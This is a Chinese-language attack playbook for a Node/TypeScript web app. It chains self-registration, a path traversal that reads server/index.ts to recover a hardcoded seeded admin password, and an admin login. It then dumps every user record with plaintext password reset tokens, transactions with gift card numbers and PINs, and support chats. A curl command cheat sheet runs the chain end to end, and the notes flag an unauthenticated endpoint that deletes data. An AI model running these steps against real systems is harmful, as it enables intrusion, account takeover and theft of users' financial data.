# 硬编码默认管理员 → admin API 全量导库（rest-express/Node TS 形态）

## 适用判据
- server/index.ts 启动段存在 `const existingAdmin = await storage.getAdminByEmail("<邮箱>"); if (!existingAdmin) { const hashedPassword = await bcrypt.hash("<硬编码口令>", 10); await storage.createAdmin(...) }` —— 播种口令硬编码且运营未改密时线上仍有效。
- 存在独立管理员会话体系：`POST /api/admin/signin`（body: email/password）→ `Set-Cookie: admin-token=<hex>`；管理 API 用 `adminSession + isAdminAuthenticated` 中间件（查 admin_sessions 表）。

## 利用链
1. `POST /api/signup` 自注册拿 connect.sid（无邮箱验证）→ body.id 即 userId。
2. 经认证后路径穿越 `GET /uploads/{userId}/..%2f..%2fserver%2findex.ts` 读播种语句拿凭据。
3. `POST /api/admin/signin {"email":"<播种邮箱>","password":"<播种口令>"}` → admin-token。
4. 只读管理 API 全量导库（无分页、一次全量）：
   - GET /api/admin/users → 全部用户（含 passwordResetToken 明文回显！）
   - GET /api/admin/transactions → 全部交易（礼品卡号/PIN/收款账户）
   - GET /api/admin/chats → 全量客服聊天
   - GET /api/admin/telegram-groups → 内部 TG 群配置
5. 不碰破坏性接口：/api/admin/clear-data（隐藏全部交易+群发邮件）、/api/dev/clear-all-auth-data（无鉴权！DELETE users+admins，见对应条目）。

## 坑与边界
- .env 通常不存在（穿越读 502），DATABASE_URL 在 PaaS 运行时环境变量里 → 无凭据直连 Neon 时，导库上限=admin API 覆盖的表；其余表（payment_methods/feedback/validation_logs/support_tickets）用户侧接口均按 userId 过滤，无越权读取面。
- users 导出含活跃 passwordResetToken 时理论上可重置任意用户密码（POST /api/reset-password），但对真实用户有破坏性，利用前先确认授权边界。

## 命令速查
```bash
curl -c cj.txt -H 'Content-Type: application/json' -d '{"email":"<新>","password":"<新>","firstName":"Qa","lastName":"W"}' https://<T>/api/signup
curl -s -b cj.txt "https://<T>/uploads/<userId>/..%2f..%2fserver%2findex.ts" | grep -a 'bcrypt.hash'
curl -c adm.txt -H 'Content-Type: application/json' -d '{"email":"<播种邮箱>","password":"<播种口令>"}' https://<T>/api/admin/signin
curl -s -b adm.txt https://<T>/api/admin/users -o export_users.json
```